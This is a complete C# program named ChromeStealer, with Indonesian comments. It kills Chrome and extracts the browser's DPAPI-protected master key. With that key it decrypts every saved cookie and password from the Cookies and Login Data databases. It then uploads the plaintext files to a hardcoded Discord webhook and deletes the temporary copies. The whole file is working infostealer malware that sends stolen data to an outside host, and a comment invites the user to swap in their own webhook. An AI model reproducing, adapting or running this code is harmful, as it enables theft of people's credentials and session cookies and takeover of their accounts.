using System;
using System.IO;
using System.Net;
using System.Text;
using System.Diagnostics;
using System.Security.Cryptography;
using Newtonsoft.Json.Linq;
using System.Data.SQLite;

// BouncyCastle
using Org.BouncyCastle.Crypto.Engines;
using Org.BouncyCastle.Crypto.Modes;
using Org.BouncyCastle.Crypto.Parameters;

namespace ChromeStealer
{
    class Program
    {
        // === GANTI WEBHOOK DISCORD KAMU DI SINI ===
        static string webhook = "https://discordapp.com/api/webhooks/1474416812723798108/GcGyT2YjAUS-pgY8ZAeyYBptD2rJZtdKPZKRQdDUvPSITNrO3LTmveDkGEIywqswxcDr";

        static void Main(string[] args)
        {
            ServicePointManager.Expect100Continue = true;
            ServicePointManager.SecurityProtocol = SecurityProtocolType.Tls12;

            try
            {
                SendMsg("🚀 **Starting Chrome Data Extraction**");

                // Kill semua proses Chrome
                foreach (var proc in Process.GetProcessesByName("chrome"))
                {
                    try { proc.Kill(); } catch { }
                }
                System.Threading.Thread.Sleep(3000);

                string appData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
                string chromePath = Path.Combine(appData, @"Google\Chrome\User Data");

                if (!Directory.Exists(chromePath))
                {
                    SendMsg("❌ Chrome tidak ditemukan!");
                    return;
                }

                string localStatePath = Path.Combine(chromePath, "Local State");
                string masterKeyB64 = GetMasterKey(localStatePath);

                if (string.IsNullOrEmpty(masterKeyB64))
                {
                    SendMsg("❌ Gagal mendapatkan Master Key!");
                    return;
                }

                SendMsg("🔑 **Master Key berhasil diekstrak**");

                string[] targets = {
                    Path.Combine(chromePath, "Default", "Network", "Cookies"),
                    Path.Combine(chromePath, "Default", "Login Data")
                };

                using (WebClient client = new WebClient())
                {
                    foreach (string dbPath in targets)
                    {
                        if (!File.Exists(dbPath))
                        {
                            SendMsg($"⚠️ File tidak ditemukan: {Path.GetFileName(dbPath)}");
                            continue;
                        }

                        string fileName = Path.GetFileName(dbPath);
                        string tempDb = Path.Combine(Path.GetTempPath(), fileName + "_temp.db");

                        try
                        {
                            File.Copy(dbPath, tempDb, true);

                            string decrypted = DecryptChromeData(tempDb, masterKeyB64, fileName);

                            string outputPath = Path.Combine(Path.GetTempPath(), fileName + "_decrypted.txt");
                            File.WriteAllText(outputPath, decrypted);

                            client.UploadFile(webhook, "POST", outputPath);

                            SendMsg($"✅ **Berhasil dikirim:** {fileName}");

                            // Bersihkan file sementara
                            File.Delete(outputPath);
                            File.Delete(tempDb);
                        }
                        catch (Exception ex)
                        {
                            SendMsg($"❌ Error saat memproses {fileName}: {ex.Message}");
                        }
                    }
                }

                SendMsg("🏁 **Ekstraksi selesai!**");
            }
            catch (Exception ex)
            {
                SendMsg($"💀 **Fatal Error:** {ex.Message}");
            }
        }

        static string GetMasterKey(string localStatePath)
        {
            try
            {
                string json = File.ReadAllText(localStatePath);
                JObject jObj = JObject.Parse(json);
                string encryptedKey = jObj["os_crypt"]["encrypted_key"].ToString();

                byte[] encKeyBytes = Convert.FromBase64String(encryptedKey);
                byte[] dpapiKey = new byte[encKeyBytes.Length - 5];
                Array.Copy(encKeyBytes, 5, dpapiKey, 0, dpapiKey.Length);

                byte[] masterKey = ProtectedData.Unprotect(dpapiKey, null, DataProtectionScope.CurrentUser);
                return Convert.ToBase64String(masterKey);
            }
            catch (Exception ex)
            {
                SendMsg($"❌ Gagal ambil Master Key: {ex.Message}");
                return null;
            }
        }

        static string DecryptChromeData(string dbPath, string masterKeyB64, string dataType)
        {
            StringBuilder sb = new StringBuilder();
            byte[] masterKey = Convert.FromBase64String(masterKeyB64);

            try
            {
                using (SQLiteConnection conn = new SQLiteConnection($"Data Source={dbPath};Version=3;"))
                {
                    conn.Open();

                    if (dataType.Contains("Cookies"))
                    {
                        sb.AppendLine("=== DECRYPTED COOKIES ===");
                        sb.AppendLine("Name\tHost\tPath\tValue");

                        using (SQLiteCommand cmd = new SQLiteCommand("SELECT name, host_key, path, encrypted_value FROM cookies", conn))
                        using (SQLiteDataReader reader = cmd.ExecuteReader())
                        {
                            while (reader.Read())
                            {
                                string name = reader["name"].ToString();
                                string host = reader["host_key"].ToString();
                                string path = reader["path"].ToString();
                                byte[] encValue = (byte[])reader["encrypted_value"];

                                string value = DecryptValue(encValue, masterKey);
                                sb.AppendLine($"{name}\t{host}\t{path}\t{value}");
                            }
                        }
                    }
                    else if (dataType.Contains("Login Data"))
                    {
                        sb.AppendLine("=== DECRYPTED PASSWORDS ===");
                        sb.AppendLine("URL\tUsername\tPassword");

                        using (SQLiteCommand cmd = new SQLiteCommand("SELECT origin_url, username_value, password_value FROM logins", conn))
                        using (SQLiteDataReader reader = cmd.ExecuteReader())
                        {
                            while (reader.Read())
                            {
                                string url = reader["origin_url"].ToString();
                                string user = reader["username_value"].ToString();
                                byte[] encPass = (byte[])reader["password_value"];

                                string pass = DecryptValue(encPass, masterKey);
                                sb.AppendLine($"{url}\t{user}\t{pass}");
                            }
                        }
                    }
                }
            }
            catch (Exception ex)
            {
                sb.AppendLine($"Error membaca database: {ex.Message}");
            }

            return sb.ToString();
        }

        static string DecryptValue(byte[] encryptedData, byte[] masterKey)
        {
            if (encryptedData == null || encryptedData.Length < 31)
                return "[Data kosong / terlalu pendek]";

            try
            {
                string version = Encoding.ASCII.GetString(encryptedData, 0, 3);

                if (version == "v10" || version == "v11" || version.StartsWith("v2"))
                {
                    // Format Chrome: [v10/v11] [12 byte nonce] [ciphertext] [16 byte tag]
                    byte[] nonce = new byte[12];
                    Array.Copy(encryptedData, 3, nonce, 0, 12);

                    int cipherLen = encryptedData.Length - 3 - 12 - 16;
                    if (cipherLen <= 0) return "[Panjang data tidak valid]";

                    byte[] cipherText = new byte[cipherLen];
                    Array.Copy(encryptedData, 15, cipherText, 0, cipherLen);

                    byte[] tag = new byte[16];
                    Array.Copy(encryptedData, encryptedData.Length - 16, tag, 0, 16);

                    // AES-GCM Decrypt dengan BouncyCastle
                    GcmBlockCipher cipher = new GcmBlockCipher(new AesEngine());
                    AeadParameters parameters = new AeadParameters(new KeyParameter(masterKey), 128, nonce, null);

                    cipher.Init(false, parameters); // false = decrypt

                    byte[] input = new byte[cipherText.Length + tag.Length];
                    Array.Copy(cipherText, 0, input, 0, cipherText.Length);
                    Array.Copy(tag, 0, input, cipherText.Length, tag.Length);

                    byte[] decrypted = new byte[cipher.GetOutputSize(input.Length)];
                    int len = cipher.ProcessBytes(input, 0, input.Length, decrypted, 0);
                    len += cipher.DoFinal(decrypted, len);

                    return Encoding.UTF8.GetString(decrypted, 0, len).TrimEnd('\0');
                }
                else if (encryptedData[0] == 0x01) // DPAPI lama
                {
                    byte[] dpapiData = new byte[encryptedData.Length - 5];
                    Array.Copy(encryptedData, 5, dpapiData, 0, dpapiData.Length);
                    byte[] plain = ProtectedData.Unprotect(dpapiData, null, DataProtectionScope.CurrentUser);
                    return Encoding.UTF8.GetString(plain);
                }

                return "[Format enkripsi tidak dikenal: " + version + "]";
            }
            catch (Exception ex)
            {
                return $"[Gagal decrypt: {ex.Message}]";
            }
        }

        static void SendMsg(string message)
        {
            try
            {
                using (WebClient client = new WebClient())
                {
                    client.Headers[HttpRequestHeader.ContentType] = "application/json";
                    string json = "{\"content\":\"" + message.Replace("\"", "\\\"").Replace("\n", "\\n") + "\"}";
                    client.UploadString(webhook, json);
                }
            }
            catch { }
        }
    }
}